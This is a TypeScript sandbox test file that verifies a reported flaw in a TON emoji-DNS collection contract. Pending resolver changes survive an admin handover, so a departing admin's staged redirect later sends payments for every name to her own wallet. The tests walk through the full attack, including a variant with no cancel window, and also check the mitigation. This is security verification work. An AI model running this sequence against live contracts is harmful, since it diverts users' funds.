// verify_0.spec.ts — INDEPENDENT VERIFICATION of the claim that AcceptAdmin
// clears `pendingMinter` but not `dns.pendingResolver`, leaving the departing
// admin a zone-wide redirect that fires after the handover completes.
//
// Structure:
//   1. CONTROL A — does AcceptAdmin actually run and actually clear the sibling
//      slot in MY harness? (If not, everything below is my own bug.)
//   2. CONTROL B — with no hostile staging, the zone resolves to the owner.
//   3. THE CLAIM — staged one minute before the handover matures, the resolver
//      pointer survives AcceptAdmin and lands under the new admin.
//   4. THE GOOD PATH — the new admin CAN still cancel it. How much does that
//      mitigation actually buy?
import { describe, it, expect, beforeEach } from 'vitest';
import { Address, Cell, beginCell, contractAddress, toNano } from '@ton/core';
import { SandboxContract, TreasuryContract, internal } from '@ton/sandbox';
import { deployStack, GRAM, Stack, exitOf, RES_CODE } from '../_fixture';
import {
    regNameHash, uriSuffixCell, commitmentHash, commitBody, revealBody,
    signAttestationV2, setNftCollectionBody, addResolverBody,
} from '../../wrappers/EmojiRegistrarV4';
import {
    setResolverBody, applyResolverBody, cancelResolverBody,
    changeAdminBody, acceptAdminBody, setMinterBody, applyMinterBody,
    lockHandoverBody, COLLECTION_HANDOVER_TIMELOCK as T48, announceMinterBody } from '../../wrappers/EmojiNft';
import {
    setRecordBody, walletRecordCell, syncNameOwnerBody, resolverStorageCell,
    CATEGORY_WALLET,
} from '../../wrappers/EmojiResolverV2';
import { resolve } from '../../wrappers/tonDnsClient';

const NAME = '\u{1F680}\u{1F319}';
const ERR_TIMELOCK_ACTIVE = 411;
const ERR_NOTHING_PENDING = 412;

let s: Stack;
let alice: SandboxContract<TreasuryContract>;      // the honest name holder
let mallory: SandboxContract<TreasuryContract>;    // the outgoing/compromised admin
let successor: SandboxContract<TreasuryContract>;  // the incoming admin
let bystander: SandboxContract<TreasuryContract>;  // any address on the chain
let nameHash: bigint;
let evilResolver: Address;

async function ask(at: Address, bytes: Buffer, category: bigint = CATEGORY_WALLET) {
    const r = await s.bc.runGetMethod(at, 'dnsresolve', [
        { type: 'slice', cell: beginCell().storeBuffer(bytes).endCell() } as any,
        { type: 'int', value: category } as any,
    ]);
    if (r.exitCode !== 0) throw new Error(`dnsresolve exit ${r.exitCode}`);
    const e: any = r.stack[1];
    return { bits: Number((r.stack[0] as any).value), data: (e?.type === 'cell' ? e.cell : null) };
}

const client = async (address: string, _m: string,
                      args: { subdomain: Buffer; category: bigint }) => {
    const r = await ask(Address.parse(address), args.subdomain, args.category);
    return { bits: r.bits, data: r.data };
};

/** Walk the zone exactly as a wallet would: start at the collection. */
async function walk() {
    return await resolve(client, s.collection.toString(), NAME);
}

async function collectionResolver() {
    const r = await s.bc.runGetMethod(s.collection, 'collection_resolver', []);
    const sr = r.stackReader;
    return { resolver: sr.readAddress(), pending: sr.readAddressOpt(), at: sr.readNumber() };
}

/** The getter R7-11 shipped as "the warning window". */
async function handover() {
    const r = await s.bc.runGetMethod(s.collection, 'handover', []);
    const sr = r.stackReader;
    return {
        admin: sr.readAddress(), pendingAdmin: sr.readAddressOpt(), pendingAdminAt: sr.readNumber(),
        minter: sr.readAddress(), pendingMinter: sr.readAddressOpt(), pendingMinterAt: sr.readNumber(),
        locked: sr.readBoolean(),
    };
}

beforeEach(async () => {
    s = await deployStack();
    alice = await s.bc.treasury('alice');
    mallory = await s.bc.treasury('mallory');
    successor = await s.bc.treasury('successor');
    bystander = await s.bc.treasury('bystander');

    // --- bootstrap wiring (instant, handoverLocked still false) ---
    await s.admin.send({ to: s.registrar, value: GRAM('0.2'), body: setNftCollectionBody(s.collection) });
    // R24-4: staging is only half the wiring — the collection must acknowledge.
    await s.admin.send({ to: s.collection, value: GRAM('0.2'), body: announceMinterBody() });
    await s.admin.send({ to: s.registrar, value: GRAM('0.2'), body: addResolverBody(s.resolver) });
    await s.admin.send({ to: s.collection, value: GRAM('0.1'), body: setResolverBody(s.resolver) });

    // --- alice registers the name and publishes her own wallet record ---
    nameHash = regNameHash(NAME);
    const content = uriSuffixCell(NAME);
    await alice.send({ to: s.registrar, value: GRAM('0.1'),
        body: commitBody(commitmentHash(nameHash, 0x5a17n, alice.address)) });
    s.bc.now! += 120;
    await alice.send({ to: s.registrar, value: GRAM('120'),
        body: revealBody({ nameHash, salt: 0x5a17n, emojiCount: 2, numYears: 1,
            newOwner: alice.address, name: NAME, content,
            signature: signAttestationV2(nameHash, 2, content, s.signer.secretKey, 4102444800, s.registrar, alice.address) }) });
    await alice.send({ to: s.resolver, value: GRAM('0.1'),
        body: setRecordBody({ labelHash: nameHash, category: CATEGORY_WALLET,
            record: walletRecordCell(alice.address) }) });

    // --- mallory stands up a record contract she fully controls ---
    const evilData = resolverStorageCell({ admin: mallory.address, registrar: mallory.address });
    evilResolver = contractAddress(0, { code: RES_CODE(), data: evilData });
    await s.bc.sendMessage(internal({
        from: mallory.address, to: evilResolver, value: GRAM('5'),
        body: beginCell().endCell(), stateInit: { code: RES_CODE(), data: evilData },
    }));
    // she binds ALICE'S name inside her own contract and points it at herself.
    // Nothing here touches any contract alice or the project owns.
    await mallory.send({ to: evilResolver, value: GRAM('0.1'),
        body: syncNameOwnerBody({ labelHash: nameHash, newOwner: mallory.address, expiresAt: 0 }) });
    await mallory.send({ to: evilResolver, value: GRAM('0.1'),
        body: setRecordBody({ labelHash: nameHash, category: CATEGORY_WALLET,
            record: walletRecordCell(mallory.address) }) });

    // --- production posture: mallory is the sitting admin, lock is pulled ---
    await s.admin.send({ to: s.collection, value: GRAM('0.2'), body: changeAdminBody(mallory.address) });
    // ChangeAdmin is instant while bootstrapping, so mallory pulls the lock
    await mallory.send({ to: s.collection, value: GRAM('0.2'), body: lockHandoverBody() });
    expect((await handover()).admin.toString()).toBe(mallory.address.toString());
    expect((await handover()).locked).toBe(true);
});

// ===========================================================================
describe('CONTROL — the harness itself', () => {
    it('the zone resolves to the holder before anything hostile happens', async () => {
        const r = await walk();
        expect(r.ok, r.reason).toBe(true);
        expect(r.address!.toString()).toBe(alice.address.toString());
        expect(r.hops.map(h => h.resolver))
            .toEqual([s.collection.toString(), s.resolver.toString()]);
    });

    it('AcceptAdmin DOES kill a minter staged by the outgoing admin (R7-12 works)', async () => {
        const t0 = s.bc.now!;
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: changeAdminBody(successor.address) });
        s.bc.now = t0 + T48 - 60;
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: setMinterBody(bystander.address) });
        expect((await handover()).pendingMinter!.toString()).toBe(bystander.address.toString());

        s.bc.now = t0 + T48 + 1;
        expect(exitOf(await successor.send({ to: s.collection, value: GRAM('0.2'), body: acceptAdminBody() }),
                      s.collection)).toBe(0);

        const h = await handover();
        expect(h.admin.toString()).toBe(successor.address.toString());
        expect(h.pendingMinter, 'R7-12 cleared it').toBeNull();

        s.bc.now = t0 + 2 * T48 + 10;
        expect(exitOf(await bystander.send({ to: s.collection, value: GRAM('0.2'), body: applyMinterBody() }),
                      s.collection)).toBe(ERR_NOTHING_PENDING);
    });
});

// ===========================================================================
describe('THE CLAIM — the same manoeuvre on the DNS pointer', () => {
    it('pendingResolver survives AcceptAdmin and lands under the new admin', async () => {
        const t0 = s.bc.now!;

        // 1. the public, timelocked handover ceremony
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: changeAdminBody(successor.address) });

        // 2. with one minute of authority left, mallory arms the pointer
        s.bc.now = t0 + T48 - 60;
        expect(exitOf(await mallory.send({ to: s.collection, value: GRAM('0.2'),
                                          body: setResolverBody(evilResolver) }), s.collection)).toBe(0);
        const armed = await collectionResolver();
        expect(armed.resolver.toString(), 'not applied yet').toBe(s.resolver.toString());
        expect(armed.pending!.toString()).toBe(evilResolver.toString());
        expect(armed.at).toBe(t0 + 2 * T48 - 60);

        // ...and the getter R7-11 calls the warning window says nothing about it
        const hBefore = await handover();
        expect(hBefore.pendingMinter, 'handover() has no DNS field at all').toBeNull();

        // 3. the successor takes the chair
        s.bc.now = t0 + T48 + 1;
        expect(exitOf(await successor.send({ to: s.collection, value: GRAM('0.2'), body: acceptAdminBody() }),
                      s.collection)).toBe(0);
        const h = await handover();
        expect(h.admin.toString()).toBe(successor.address.toString());
        expect(h.pendingAdmin).toBeNull();
        expect(h.pendingMinter).toBeNull();
        // handover() now reads completely clean...
        // ...while the pointer is still armed, with mallory's original timer:
        const after = await collectionResolver();
        expect(after.pending!.toString(), 'THE BUG').toBe(evilResolver.toString());
        expect(after.at).toBe(armed.at);

        // 4. mallory is no longer admin — she cannot stage or cancel anything
        expect(exitOf(await mallory.send({ to: s.collection, value: GRAM('0.2'),
                                          body: setResolverBody(mallory.address) }), s.collection)).toBe(401);

        // 5. ...but ApplyResolver never asks who staged it.
        s.bc.now = after.at;
        expect(exitOf(await bystander.send({ to: s.collection, value: GRAM('0.2'), body: applyResolverBody() }),
                      s.collection)).toBe(0);
        expect((await collectionResolver()).resolver.toString()).toBe(evilResolver.toString());

        // 6. every name in the zone now walks into mallory's contract
        const r = await walk();
        expect(r.ok, r.reason).toBe(true);
        expect(r.hops.map(h2 => h2.resolver))
            .toEqual([s.collection.toString(), evilResolver.toString()]);
        expect(r.address!.toString(), 'alice\'s name pays mallory').toBe(mallory.address.toString());

        // 7. proof no per-name state was touched: the honest resolver is intact
        const direct = await s.bc.runGetMethod(s.resolver, 'name_owner', [{ type: 'int', value: nameHash } as any]);
        expect(direct.stackReader.readAddress().toString()).toBe(alice.address.toString());
    });

    it('the successor cannot undo it inside 48 hours', async () => {
        const t0 = s.bc.now!;
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: changeAdminBody(successor.address) });
        s.bc.now = t0 + T48 - 60;
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: setResolverBody(evilResolver) });
        s.bc.now = t0 + T48 + 1;
        await successor.send({ to: s.collection, value: GRAM('0.2'), body: acceptAdminBody() });
        s.bc.now = t0 + 2 * T48 - 60;
        await bystander.send({ to: s.collection, value: GRAM('0.2'), body: applyResolverBody() });
        expect((await walk()).address!.toString()).toBe(mallory.address.toString());

        // the new admin's only lever is SetResolver, which now stages
        const tFix = s.bc.now!;
        expect(exitOf(await successor.send({ to: s.collection, value: GRAM('0.2'),
                                            body: setResolverBody(s.resolver) }), s.collection)).toBe(0);
        expect((await collectionResolver()).resolver.toString()).toBe(evilResolver.toString());
        expect(exitOf(await successor.send({ to: s.collection, value: GRAM('0.2'),
                                            body: applyResolverBody() }), s.collection)).toBe(ERR_TIMELOCK_ACTIVE);
        // still misdirecting one second before the fix matures
        s.bc.now = tFix + T48 - 1;
        expect((await walk()).address!.toString()).toBe(mallory.address.toString());
        s.bc.now = tFix + T48;
        await successor.send({ to: s.collection, value: GRAM('0.2'), body: applyResolverBody() });
        expect((await walk()).address!.toString()).toBe(alice.address.toString());
    });
});

// ===========================================================================
describe('THE MITIGATION — how much does CancelResolver buy?', () => {
    it('a successor who KNOWS to read collection_resolver() can cancel it', async () => {
        const t0 = s.bc.now!;
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: changeAdminBody(successor.address) });
        s.bc.now = t0 + T48 - 60;
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: setResolverBody(evilResolver) });
        s.bc.now = t0 + T48 + 1;
        await successor.send({ to: s.collection, value: GRAM('0.2'), body: acceptAdminBody() });

        // the pending change IS publicly readable the whole time — just not in
        // handover(), the getter documented as the warning window.
        expect((await collectionResolver()).pending!.toString()).toBe(evilResolver.toString());
        expect(exitOf(await successor.send({ to: s.collection, value: GRAM('0.2'),
                                            body: cancelResolverBody() }), s.collection)).toBe(0);
        expect((await collectionResolver()).pending).toBeNull();

        s.bc.now = t0 + 2 * T48 + 10;
        expect(exitOf(await bystander.send({ to: s.collection, value: GRAM('0.2'), body: applyResolverBody() }),
                      s.collection)).toBe(ERR_NOTHING_PENDING);
        expect((await walk()).address!.toString()).toBe(alice.address.toString());
    });

    it('CO-STAGED: staging both at t0 leaves NO cancel window at all', async () => {
        const t0 = s.bc.now!;
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: changeAdminBody(successor.address) });
        await mallory.send({ to: s.collection, value: GRAM('0.2'), body: setResolverBody(evilResolver) });
        expect((await collectionResolver()).at).toBe(t0 + T48);

        s.bc.now = t0 + T48 + 1;
        expect(exitOf(await successor.send({ to: s.collection, value: GRAM('0.2'), body: acceptAdminBody() }),
                      s.collection)).toBe(0);
        // same second, no intervening block for the successor to act in
        expect(exitOf(await bystander.send({ to: s.collection, value: GRAM('0.2'), body: applyResolverBody() }),
                      s.collection)).toBe(0);
        expect((await walk()).address!.toString()).toBe(mallory.address.toString());
    });
});
